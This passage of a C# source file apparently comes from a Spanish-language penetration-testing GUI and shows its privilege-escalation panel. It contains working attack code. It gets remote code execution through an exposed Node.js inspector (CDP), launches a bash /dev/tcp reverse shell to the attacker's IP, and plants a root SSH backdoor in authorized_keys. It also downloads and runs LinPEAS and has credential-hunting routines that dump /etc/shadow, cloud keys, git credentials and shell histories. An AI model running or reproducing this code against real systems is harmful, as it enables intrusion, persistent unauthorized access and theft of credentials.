            var rsCmd = $"bash -c 'bash -i >& /dev/tcp/{attackerIp}/{lport} 0>&1'";
            _ = Task.Run(async () => { try { await RunCdpCommand(wsUrl, rsCmd); } catch { } });

            AppendOut("[*] Cambia a la pestaña Netcat → shell root interactiva.\n");
            AppendOut("[*] Auto-TTY se activa al conectar si está marcado en Netcat.\n");
            SetStatus($"ROOT shell → pestaña Netcat :{lport}");
        }

        // Shared CDP helper — runs one command via Python3 WebSocket, returns output
        private async Task<string> RunCdpCommand(string wsUrl, string cmd, bool isJs = false)
        {
            var py  = BuildCdpScript(wsUrl, cmd, isJs);
            var tmp = $"/tmp/cdp_{DateTime.Now.Ticks}.py";
            await App.Wsl.RunAsync($"cat > {tmp} << 'PYEOF'\n{py}\nPYEOF");
            var output = await App.Wsl.RunAsync($"python3 {tmp} 2>&1");
            await App.Wsl.RunAsync($"rm -f {tmp}");
            return output;
        }

        // SSH backdoor via CDP → copy authorized_keys to root, reconnect as root
        private async void BtnCdpSshBackdoor_Click(object sender, RoutedEventArgs e)
        {
            var port = TxtCdpPort.Text.Trim().IfEmpty2("8888");
            Start("CDP → instalando backdoor SSH en root...");
            try
            {
                var json  = await _http.GetStringAsync($"http://127.0.0.1:{port}/json");
                var wsUrl = JArray.Parse(json).First?["webSocketDebuggerUrl"]?.ToString();
                if (string.IsNullOrEmpty(wsUrl)) { AppendOut("[!] Sin WS URL — usa 'Listar targets' primero.\n"); return; }

                AppendOut($"[CDP] WS: {wsUrl}\n");
                AppendOut("[*] Paso 1: Verificando que corremos como root...\n");
                var idOut = await RunCdpCommand(wsUrl, "id");
                AppendOut($"  {idOut.Trim()}\n");
                if (!idOut.Contains("uid=0"))
                {
                    AppendOut("[!] El proceso Node.js NO corre como root. Backdoor SSH no funcionará.\n");
                    SetStatus("No es root"); return;
                }

                AppendOut("[*] Paso 2: Generando clave SSH en WSL e inyectando en /root/.ssh/...\n");
                // Generate a fresh key in WSL so we don't depend on engineer having one
                await App.Wsl.RunAsync("[ -f /tmp/root_key ] || ssh-keygen -t ed25519 -N '' -f /tmp/root_key -C 'root_backdoor' 2>/dev/null");
                var pubKey  = (await App.Wsl.RunAsync("cat /tmp/root_key.pub 2>/dev/null")).Trim();
                var user    = SshUser;
                if (string.IsNullOrEmpty(pubKey))
                {
                    AppendOut("[!] No se pudo generar clave SSH en WSL.\n");
                    return;
                }
                AppendOut($"  Pub key: {pubKey[..Math.Min(60, pubKey.Length)]}...\n");
                var cpCmd  = $"mkdir -p /root/.ssh; echo '{pubKey}' >> /root/.ssh/authorized_keys; chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys; echo BACKDOOR_OK";
                var cpOut  = await RunCdpCommand(wsUrl, cpCmd);
                if (!cpOut.Contains("BACKDOOR_OK"))
                {
                    AppendOut($"[!] Fallo en copia: {cpOut.Trim()}\n");
                    SetStatus("Error backdoor"); return;
                }
                AppendOut("[+] ¡Clave SSH instalada en /root/.ssh/authorized_keys!\n");

                AppendOut("[*] Paso 3: Verificando SSH como root con la nueva clave...\n");
                var testSsh = await App.Wsl.RunAsync(
                    $"ssh -i /tmp/root_key -o StrictHostKeyChecking=no -o BatchMode=yes -o ConnectTimeout=5 -p {SshPort} root@{SshHost} 'id && cat /root/root.txt 2>/dev/null' 2>&1");
                AppendOut($"  SSH root: {testSsh.Trim()}\n");

                if (testSsh.Contains("uid=0"))
                {
                    AppendOut($"\n{new string('═', 50)}\n  SSH ROOT CONFIRMADO\n{new string('═', 50)}\n");
                    AppendOut(testSsh.Trim() + "\n" + new string('═', 50) + "\n\n");
                    Dispatcher.BeginInvoke(() =>
                    {
                        TxtPrivSshUser.Text     = "root";
                        TxtSshStatus.Text       = "✓ root@" + SshHost;
                        TxtSshStatus.Foreground = new SolidColorBrush(Color.FromRgb(0xFF, 0x33, 0x55));
                        TxtFindings.Text        = "✓ ROOT OBTENIDO";
                    });
                    AppendOut("[*] Abriendo consola interactiva root → pestaña Netcat...\n");
                    var passArg2 = !string.IsNullOrEmpty(SshPass)
                        ? $"sshpass -p '{SshPass.Replace("'", "'\\''")}' "
                        : "";
                    var rootCmd2 = $"{passArg2}ssh -tt -o StrictHostKeyChecking=no -o BatchMode=yes -p {SshPort} root@{SshHost}";
                    var nc2 = MainWindow.Instance.NetcatPanel;
                    MainWindow.Instance.NavigateTo("Netcat");
                    _ = Task.Run(async () =>
                    {
                        await Task.Delay(400);
                        await nc2.Dispatcher.BeginInvoke(async () =>
                            await nc2.StartSshSession(rootCmd2, "SSH ROOT"));
                    });
                    SetStatus("¡ROOT! Consola abierta en pestaña Netcat");
                }
                else
                {
                    AppendOut("[~] SSH root aún no responde (¿PermitRootLogin no? Prueba reverse shell).\n");
                    SetStatus("Backdoor instalado — comprueba PermitRootLogin");
                }
            }
            catch (Exception ex) { AppendOut($"[!] {ex.Message}\n"); SetStatus("Error"); }
        }

        // Reverse shell as root via CDP → nc listener in WSL
        private async void BtnCdpRootRevShell_Click(object sender, RoutedEventArgs e)
        {
            var port = TxtCdpPort.Text.Trim().IfEmpty2("8888");
            Start("CDP → reverse shell root...");
            try
            {
                var json  = await _http.GetStringAsync($"http://127.0.0.1:{port}/json");
                var wsUrl = JArray.Parse(json).First?["webSocketDebuggerUrl"]?.ToString();
                if (string.IsNullOrEmpty(wsUrl)) { AppendOut("[!] Sin WS URL.\n"); return; }

                // Get attacker VPN IP (tun0 first, then eth0)
                var attackerIp = (await App.Wsl.RunAsync(
                    "ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1 | head -1")).Trim();
                if (string.IsNullOrEmpty(attackerIp))
                    attackerIp = (await App.Wsl.RunAsync(
                        "ip addr show eth0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1 | head -1")).Trim();

                if (string.IsNullOrEmpty(attackerIp))
                {
                    AppendOut("[!] No se pudo detectar la IP del atacante (tun0/eth0).\n");
                    AppendOut("    Introduce tu IP VPN manualmente en TxtCdpCmd y usa 'RCE vía CDP' con:\n");
                    AppendOut("    bash -c 'bash -i >& /dev/tcp/TU_IP/4444 0>&1'\n");
                    SetStatus("IP no detectada"); return;
                }

                const int lport = 4444;
                AppendOut($"[*] IP atacante: {attackerIp} — abriendo listener en Netcat tab (:{lport})...\n");

                var nc2 = MainWindow.Instance.NetcatPanel;
                MainWindow.Instance.NavigateTo("Netcat");
                _ = Task.Run(async () =>
                {
                    await Task.Delay(300);
                    await nc2.Dispatcher.BeginInvoke(async () => await nc2.StartNcListener(lport));
                });
                await Task.Delay(900);

                AppendOut($"[*] Disparando reverse shell vía CDP...\n");
                var rsCmd = $"bash -c 'bash -i >& /dev/tcp/{attackerIp}/{lport} 0>&1'";
                _ = Task.Run(async () => { try { await RunCdpCommand(wsUrl, rsCmd); } catch { } });

                AppendOut("[*] Cambia a la pestaña Netcat → shell root interactiva con auto-TTY.\n");
                AppendOut($"[*] Para detener el listener: botón STOP\n");
                SetStatus($"Listener activo :{lport} — esperando shell root");
            }
            catch (Exception ex) { AppendOut($"[!] {ex.Message}\n"); SetStatus("Error"); }
        }

        private static string BuildCdpScript(string wsUrl, string cmd, bool isJs = false)
        {
            // process.mainModule.require is needed — bare require() fails in Node inspector context
            var expression = isJs ? cmd
                : $"process.mainModule.require('child_process').execSync({EscapePy(cmd)}).toString()";
            return $@"import socket,base64,os,json,struct,urllib.parse,time,sys
u=urllib.parse.urlparse({EscapePy(wsUrl)})
host=u.hostname or '127.0.0.1';port=u.port or 80;path=u.path or '/'
# Try up to 3 times (previous session may have left socket half-open)
for attempt in range(3):
    try:
        sock=socket.create_connection((host,port),timeout=10)
        sock.settimeout(30)
        break
    except Exception as e:
        if attempt==2:print('[conn error]',e);sys.exit(1)
        time.sleep(2)
key=base64.b64encode(os.urandom(16)).decode()
hs=('GET '+path+' HTTP/1.1\r\nHost: '+host+':'+str(port)+'\r\n'
    'Upgrade: websocket\r\nConnection: Upgrade\r\n'
    'Sec-WebSocket-Key: '+key+'\r\nSec-WebSocket-Version: 13\r\n\r\n')
sock.send(hs.encode())
resp=b''
while b'\r\n\r\n' not in resp:resp+=sock.recv(4096)
if b'101' not in resp:print('[ws error] bad handshake:',resp[:200]);sys.exit(1)
def ra(s,n):
    d=b''
    while len(d)<n:
        c=s.recv(n-len(d))
        if not c:raise ConnectionError('closed')
        d+=c
    return d
def ws_send(s,obj):
    d=json.dumps(obj).encode();mask=os.urandom(4);l=len(d)
    h=b'\x81'+(bytes([l|0x80]) if l<126 else b'\xfe'+struct.pack('>H',l)+mask if l<65536 else b'\xff'+struct.pack('>Q',l)+mask)
    if l<126:h+=mask
    s.send(h+bytes(b^mask[i%4] for i,b in enumerate(d)))
def ws_recv(s):
    h=ra(s,2);b1=h[1]&0x7f
    l=(struct.unpack('>H',ra(s,2))[0] if b1==126 else struct.unpack('>Q',ra(s,8))[0] if b1==127 else b1)
    raw=ra(s,l)
    try:return json.loads(raw.decode('utf-8','replace'))
    except:return {{}}
# Initialize and unpause
ws_send(sock,{{'id':0,'method':'Runtime.enable','params':{{}}}})
ws_send(sock,{{'id':0,'method':'Runtime.runIfWaitingForDebugger','params':{{}}}})
time.sleep(0.3)
# Send evaluate (synchronous execSync — no awaitPromise needed)
ws_send(sock,{{'id':1,'method':'Runtime.evaluate','params':{{'expression':{EscapePy(expression)},'returnByValue':True,'awaitPromise':False}}}})
# Drain until id==1; print all events as debug
for _ in range(50):
    try:
        r=ws_recv(sock)
        rid=r.get('id')
        if rid==1:
            res=r.get('result',{{}})
            val=res.get('result',{{}})
            exc=res.get('exceptionDetails')
            if exc:print('[CDP EXC]',exc.get('text',''),exc.get('exception',{{}}).get('description',''))
            elif 'value' in val:print(val['value'],end='')
            else:print(json.dumps(val,indent=2))
            break
        # Print events for debugging
        method=r.get('method','')
        if method and method not in ('Runtime.executionContextCreated','Runtime.consoleAPICalled'):
            print('[event]',method,file=sys.stderr)
    except Exception as e:
        print('[recv]',e);break
try:
    sock.send(b'\x88\x80'+os.urandom(4))  # send close frame
except:pass
sock.close()
";
        }

        private static string EscapePy(string s) =>
            "\"" + s.Replace("\\", "\\\\").Replace("\"", "\\\"").Replace("\n", "\\n") + "\"";

        // ── AUTO ENUM ─────────────────────────────────────────────────
        private async void BtnLinPeas_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Descargando y ejecutando LinPEAS en el target...");
            // Use -tt to force TTY (ensures output flushes) and longer timeout
            var cmd = "export TERM=xterm; curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh -o /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh && bash /tmp/linpeas.sh 2>&1";
            try { await RunOnTarget(cmd); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSysInfo_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Recopilando información del sistema...");
            var cmd = @"echo '=== SISTEMA ===' && uname -a && echo '=== USUARIO ===' && id && whoami && echo '=== HOSTNAME ===' && hostname && echo '=== OS ===' && cat /etc/os-release 2>/dev/null | head -5 && echo '=== ENV ===' && env 2>/dev/null && echo '=== PATH ===' && echo $PATH && echo '=== USUARIOS ===' && cat /etc/passwd | grep -v nologin | grep -v false && echo '=== GRUPOS ===' && groups";
            try { await RunOnTarget(cmd); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnFullCheck_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            Start("Ejecutando análisis completo de PrivEsc en el target...");
            try
            {
                AppendSection("SISTEMA");
                await RunOnTarget("uname -a && id && hostname && cat /etc/os-release 2>/dev/null | head -5");
                AppendSection("SUDO");
                await RunOnTarget("sudo -l 2>&1");
                AppendSection("SUID BINARIES");
                await RunOnTarget("find / -perm -4000 -type f 2>/dev/null | head -30");
                AppendSection("CAPABILITIES");
                await RunOnTarget("getcap -r / 2>/dev/null");
                AppendSection("CRON JOBS");
                await RunOnTarget("crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null; cat /etc/crontab 2>/dev/null");
                AppendSection("WRITABLE PATHS");
                await RunOnTarget("find /etc /opt /srv /tmp /var -writable -type f 2>/dev/null | grep -v proc | head -20");
                AppendSection("LISTENING PORTS");
                await RunOnTarget("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null");
                AppendSection("SSH KEYS");
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'authorized_keys' 2>/dev/null | head -10");
                AppendSection("DOCKER / CONTAINERS");
                await RunOnTarget("id | grep docker; ls -la /var/run/docker.sock 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | head -5; ls /.dockerenv 2>/dev/null && echo 'DENTRO DE DOCKER' || echo 'No parece container'");
                AppendSection("NFS");
                await RunOnTarget("cat /etc/exports 2>/dev/null");
                AppendSection("PASSWORDS EN ARCHIVOS");
                await RunOnTarget(@"grep -rn -i 'password\|secret' /var/www /opt /home --include='*.php' --include='*.conf' --include='*.env' 2>/dev/null | grep -v Binary | head -20");

                AppendSection("CREDENTIAL HUNTING");
                await RunOnTarget("cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql|ssh|ftp|curl.*-u|wget.*pass' | head -15");
                await RunOnTarget("find / -maxdepth 4 -name '.env' -o -name '.git-credentials' -o -name '.netrc' 2>/dev/null | grep -v /proc | head -10");
                await RunOnTarget("find / -type f \\( -iname '*password*' -o -iname '*credential*' -o -iname '*.kdbx' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share/doc | grep -v /usr/share/man | head -15");
                await RunOnTarget("find / -name 'credentials' -path '*/.aws/*' -o -name '*.json' -path '*/.config/gcloud/*' -o -name 'accessTokens.json' 2>/dev/null | head -10");

                AppendSection("BACKUP & DB FILES");
                await RunOnTarget("find / -type f \\( -name '*.sql' -o -name '*.sql.gz' -o -name '*.bak' -o -name '*.old' -o -name '*.backup' -o -name '*.db' -o -name '*.sqlite' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share | head -15");

                AppendSection("KERNEL EXPLOITS (searchsploit local)");
                var kernelRaw = await RunOnTargetCapture("uname -r 2>&1");
                kernelRaw = Services.WslService.StripAnsi(kernelRaw).Trim();
                AppendOut($"[*] Kernel del target: {kernelRaw}\n");
                var kshort = Regex.Match(kernelRaw, @"^\d+\.\d+").Value;
                if (!string.IsNullOrEmpty(kshort))
                    await RunLocally($"searchsploit linux kernel {kshort} 2>&1 | head -30");

                TxtFindings.Text = _findings > 0 ? $"⚠ {_findings} hallazgos" : "";
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── KERNEL ────────────────────────────────────────────────────
        private async void BtnKernel_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Kernel version del target...");
            try { await RunOnTarget("uname -a && cat /proc/version 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSploitKernel_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando exploits del kernel...");
            try
            {
                var kraw = await RunOnTargetCapture("uname -r 2>&1");
                kraw = Services.WslService.StripAnsi(kraw).Trim();
                AppendOut($"[*] Kernel: {kraw}\n");
                var ks = Regex.Match(kraw, @"^\d+\.\d+").Value;
                await RunLocally($"searchsploit linux kernel {ks} 2>&1");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SUDO ──────────────────────────────────────────────────────
        private async void BtnSudoL_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("sudo -l en el target...");
            try { await RunOnTarget("sudo -l 2>&1"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSudoVersion_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Versión de sudo en el target...");
            try
            {
                await RunOnTarget("sudo --version 2>&1");
                AppendSection("SEARCHSPLOIT SUDO (local)");
                var v = await RunOnTargetCapture("sudo --version 2>&1 | head -1");
                v = Services.WslService.StripAnsi(v).Trim();
                var m = Regex.Match(v, @"(\d+\.\d+[\.\d]*)");
                if (m.Success)
                {
                    AppendOut($"[*] Versión: {m.Value}\n");
                    await RunLocally($"searchsploit sudo {m.Value} 2>&1");
                }
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnGtfoBins_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("GTFOBins check en el target...");
            var gtfo = new[] { "vim","nano","less","more","find","awk","python","python3","perl","ruby","bash","sh","nmap","wget","curl","cp","mv","chmod","chown","tar","zip","unzip","nc","netcat","ssh","git","env","ftp","man","tee","dd","cat","head","tail" };
            try
            {
                AppendOut("[*] Comparando SUID/sudo con GTFOBins conocidos:\n");
                var suid  = await RunOnTargetCapture("find / -perm -4000 -type f 2>/dev/null");
                var sudol = await RunOnTargetCapture("sudo -l 2>/dev/null");
                foreach (var bin in gtfo)
                {
                    if (suid.Contains($"/{bin}") || sudol.Contains($"/{bin}") || sudol.Contains($" {bin}"))
                    {
                        AppendOut($"  [!] GTFOBin: {bin}  →  https://gtfobins.github.io/gtfobins/{bin}/\n");
                        _findings++;
                    }
                }
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SUID / CAPS ───────────────────────────────────────────────
        private async void BtnSuid_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando SUID en el target...");
            try { await RunOnTarget("find / -perm -4000 -type f 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnSgid_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando SGID en el target...");
            try { await RunOnTarget("find / -perm -2000 -type f 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnCaps_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Capabilities del target...");
            try { await RunOnTarget("getcap -r / 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── CRON / WRITABLE ───────────────────────────────────────────
        private async void BtnCron_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Cron jobs del target...");
            try
            {
                await RunOnTarget("echo '--- crontab ---' && crontab -l 2>/dev/null; echo '--- /etc/crontab ---' && cat /etc/crontab 2>/dev/null; echo '--- cron.d ---' && ls -la /etc/cron.d/ 2>/dev/null");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnWritable_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Archivos escribibles...");
            try { await RunOnTarget("find /etc /opt /srv /var /usr/local -writable -type f 2>/dev/null | grep -v proc | grep -v /sys"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnWorldWrite_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("World-writable files...");
            try { await RunOnTarget("find / -perm -o+w -type f 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /dev | head -40"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── SERVICES / NETWORK ────────────────────────────────────────
        private async void BtnPs_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Procesos...");
            try { await RunOnTarget("ps auxf 2>/dev/null || ps -ef 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnListenPorts_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Puertos en escucha...");
            try { await RunOnTarget("ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnNfs_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("NFS...");
            try { await RunOnTarget("cat /etc/exports 2>/dev/null && showmount -e localhost 2>/dev/null"); Done(); }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── FILES / CREDS ─────────────────────────────────────────────
        private async void BtnSshKeys_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Claves SSH...");
            try
            {
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' -o -name 'authorized_keys' 2>/dev/null; find / -name '*.pem' -o -name '*.key' 2>/dev/null | grep -v proc | head -20");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnPasswd_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("/etc/passwd y shadow...");
            try
            {
                await RunOnTarget("cat /etc/passwd && echo '---SHADOW---' && cat /etc/shadow 2>/dev/null || echo '[!] shadow no accesible'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnFindPasswords_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando contraseñas en archivos...");
            try
            {
                await RunOnTarget(@"grep -rn -i 'password\|passwd\|secret\|api_key\|token' /var/www /opt /home /etc --include='*.php' --include='*.conf' --include='*.ini' --include='*.env' --include='*.yml' 2>/dev/null | grep -v Binary | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnDocker_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Docker / containers...");
            try
            {
                await RunOnTarget("id | grep docker; ls -la /var/run/docker.sock 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | head -5; ls /.dockerenv 2>/dev/null && echo 'DENTRO DE DOCKER' || echo 'No container'");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── FILES BY USER ─────────────────────────────────────────────
        private async void BtnFilesByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Buscando ficheros propiedad de '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -100");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnRecentByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Ficheros modificados recientemente por '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f -mtime -30 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -80");
                AppendSection($"DIRECTORIOS CON ESCRITURA DE {user.ToUpper()}");
                await RunOnTarget($"find / -user {user} -type d -writable 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnExecByUser_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            var user = TxtFindUser.Text.Trim();
            if (string.IsNullOrEmpty(user)) { AppendOut("[!] Introduce el nombre del usuario.\n"); return; }
            Start($"Ejecutables propiedad de '{user}'...");
            try
            {
                await RunOnTarget($"find / -user {user} -type f -executable 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /run | head -60");
                AppendSection($"SCRIPTS DE {user.ToUpper()}");
                await RunOnTarget($"find / -user {user} -type f \\( -name '*.sh' -o -name '*.py' -o -name '*.pl' -o -name '*.rb' \\) 2>/dev/null | grep -v /proc | grep -v /sys | head -40");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        // ── CREDENTIAL HUNTING (LinPEAS style) ───────────────────────
        private async void BtnFullCredHunt_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            _findings = 0;
            Start("Full Credential Hunting (estilo LinPEAS)...");
            try
            {
                AppendSection("HISTORIALES DE COMANDOS");
                await RunOnTarget("cat /home/*/.bash_history /root/.bash_history 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql|ssh|ftp|curl.*-u|wget.*pass' | head -30");
                await RunOnTarget("cat /home/*/.mysql_history /root/.mysql_history 2>/dev/null | head -20");
                await RunOnTarget("cat /home/*/.psql_history /root/.psql_history 2>/dev/null | head -20");

                AppendSection("FICHEROS .ENV");
                await RunOnTarget("find / -name '.env' -o -name '.env.local' -o -name '.env.production' -o -name '.env.backup' 2>/dev/null | grep -v /proc | head -20");
                await RunOnTarget("cat /var/www/.env /var/www/*/.env /opt/*/.env /home/*/.env 2>/dev/null | grep -i -E 'pass|secret|key|token|database|db_' | head -20");

                AppendSection(".GIT-CREDENTIALS / .NETRC");
                await RunOnTarget("find / -name '.git-credentials' -o -name '.netrc' 2>/dev/null | grep -v /proc | head -10");
                await RunOnTarget("cat /home/*/.git-credentials /root/.git-credentials 2>/dev/null");
                await RunOnTarget("cat /home/*/.netrc /root/.netrc 2>/dev/null");

                AppendSection("CONFIG FILES (DB / WEB / APP)");
                await RunOnTarget(@"grep -rn -i 'password\|passwd\|db_pass\|db_password\|mysql_pwd\|pg_password' /var/www /opt /etc/apache2 /etc/nginx /etc/mysql /etc/postgresql --include='*.php' --include='*.conf' --include='*.ini' --include='*.yml' --include='*.yaml' --include='*.xml' --include='*.cfg' --include='*.cnf' --include='*.properties' 2>/dev/null | grep -v Binary | head -40");

                AppendSection("WP-CONFIG / DRUPAL / JOOMLA");
                await RunOnTarget("find / -name 'wp-config.php' -o -name 'settings.php' -o -name 'configuration.php' -o -name 'config.php' -o -name 'database.yml' -o -name 'database.php' 2>/dev/null | grep -v /proc | head -15");
                await RunOnTarget("cat $(find / -name 'wp-config.php' 2>/dev/null | head -1) 2>/dev/null | grep -i 'DB_' | head -10");

                AppendSection("SSH KEYS & CERTIFICATES");
                await RunOnTarget("find / -name 'id_rsa' -o -name 'id_ecdsa' -o -name 'id_ed25519' -o -name 'id_dsa' -o -name '*.pem' -o -name '*.key' -o -name '*.p12' -o -name '*.pfx' 2>/dev/null | grep -v /proc | grep -v /sys | head -20");
                await RunOnTarget("find / -name 'authorized_keys' 2>/dev/null | head -10");

                AppendSection("CLOUD CREDENTIALS (AWS/AZURE/GCP)");
                await RunOnTarget("find / -name 'credentials' -path '*/.aws/*' -o -name 'config' -path '*/.aws/*' 2>/dev/null | head -5");
                await RunOnTarget("cat /home/*/.aws/credentials /root/.aws/credentials 2>/dev/null");
                await RunOnTarget("find / -name 'accessTokens.json' -o -name 'azureProfile.json' 2>/dev/null | head -5");
                await RunOnTarget("find / -name '*.json' -path '*/.config/gcloud/*' 2>/dev/null | head -5");

                AppendSection("KERBEROS TICKETS");
                await RunOnTarget("find /tmp -name 'krb5cc_*' -o -name '*.keytab' 2>/dev/null; find / -name '*.keytab' 2>/dev/null | head -10");

                AppendSection("BACKUP & DB DUMPS");
                await RunOnTarget("find / -name '*.sql' -o -name '*.sql.gz' -o -name '*.sql.bak' -o -name '*.dump' -o -name '*.bak' -o -name '*.old' -o -name '*.backup' 2>/dev/null | grep -v /proc | grep -v /sys | head -25");

                AppendSection("FICHEROS CON PASSWORDS EN NOMBRE");
                await RunOnTarget("find / -type f \\( -iname '*password*' -o -iname '*passwd*' -o -iname '*credential*' -o -iname '*secret*' -o -iname '*.kdbx' -o -iname '*vault*' \\) 2>/dev/null | grep -v /proc | grep -v /sys | grep -v /usr/share/doc | grep -v /usr/share/man | head -25");

                AppendSection("PROCESOS CON CREDENCIALES VISIBLES");
                await RunOnTarget("ps auxwww 2>/dev/null | grep -i -E 'pass|secret|token|key|mysql.*-p|ssh.*-i' | grep -v grep | head -15");

                AppendSection("/ETC INTERESANTES");
                await RunOnTarget("cat /etc/shadow 2>/dev/null | grep -v ':\\*:' | grep -v ':!:' | head -20");
                await RunOnTarget("cat /etc/security/opasswd 2>/dev/null; cat /etc/master.passwd 2>/dev/null");

                TxtFindings.Text = _findings > 0 ? $"⚠ {_findings} hallazgos" : "";
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnHistories_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Historiales de comandos...");
            try
            {
                await RunOnTarget("echo '=== BASH HISTORY ===' && cat /home/*/.bash_history /root/.bash_history 2>/dev/null | tail -50");
                AppendSection("MYSQL HISTORY");
                await RunOnTarget("cat /home/*/.mysql_history /root/.mysql_history 2>/dev/null | tail -30");
                AppendSection("PSQL HISTORY");
                await RunOnTarget("cat /home/*/.psql_history /root/.psql_history 2>/dev/null | tail -30");
                AppendSection("PYTHON HISTORY");
                await RunOnTarget("cat /home/*/.python_history /root/.python_history 2>/dev/null | tail -20");
                AppendSection("LESS / NANO / VIM HISTORY");
                await RunOnTarget("cat /home/*/.lesshst /root/.lesshst 2>/dev/null | tail -15; cat /home/*/.viminfo /root/.viminfo 2>/dev/null | grep -i pass | head -10; cat /home/*/.nano_history /root/.nano_history 2>/dev/null | tail -10");
                Done();
            }
            catch (OperationCanceledException) { SetStatus("Cancelado"); }
        }

        private async void BtnConfigCreds_Click(object sender, RoutedEventArgs e)
        {
            if (!ValidateTarget()) return;
            Start("Buscando credenciales en config files...");
            try
            {
                AppendSection("WEB CONFIG FILES");
